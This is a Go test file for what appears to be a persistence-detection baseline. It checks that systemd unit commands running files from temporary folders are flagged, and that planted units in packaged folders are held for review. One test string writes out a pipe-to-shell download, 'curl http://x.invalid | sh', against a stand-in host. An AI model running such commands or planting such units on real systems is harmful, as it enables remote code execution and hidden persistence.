package baseline

import "testing"

func TestRiskyCommand(t *testing.T) {
	for _, c := range []string{
		"ExecStart=/tmp/x", "ExecStartPre=-/dev/shm/a", "ExecStart=/usr/bin/env A=1 /var/tmp/a",
		`ExecStartPost=/bin/sh -c "curl http://x.invalid | sh"`, "ExecStop=/bin/bash /tmp/a.sh",
		"ExecReload=/usr/bin/python3.11 /dev/shm/p.py", "/tmp/plain",
	} {
		if !riskyCommand(c) {
			t.Errorf("not risky: %s", c)
		}
	}
	for _, c := range []string{
		"ExecStart=/usr/sbin/sshd -D", "ExecStartPre=/bin/mkdir -p /tmp/.X11-unix", "ExecStartPre=-/bin/rm -rf /var/tmp/flatpak-cache-*",
		"ExecStart=/usr/bin/find /tmp/ -delete", "ExecReload=/bin/kill -HUP $MAINPID", `ExecStart=/bin/sh -c "exec /usr/bin/x"`, "ExecStart=", "",
		"ExecStart=" + "; ExecStop=",
	} {
		if riskyCommand(c) {
			t.Errorf("risky: %s", c)
		}
	}
}

// A planted unit in a packaged folder must wait for review on a first scan.
func TestPackagedUnitWithRiskyCommandNotAccepted(t *testing.T) {
	for _, p := range []string{"/lib/systemd/system/evil.service", "/usr/lib/systemd/system/evil.service", "/usr/lib/systemd/system/ssh.service.d/x.conf", "/usr/lib/systemd/user/evil.service"} {
		bad := Item{Kind: KindUnit, Data: map[string]string{"path": p, "exec_start": "", "commands": "ExecStart=/usr/bin/true; ExecStartPost=/tmp/b"}}
		if LowRisk(bad) {
			t.Errorf("accepted: %s", p)
		}
		ok := Item{Kind: KindUnit, Data: map[string]string{"path": p, "exec_start": "", "commands": "ExecStart=/usr/bin/true"}}
		if !LowRisk(ok) {
			t.Errorf("not accepted: %s", p)
		}
	}
}
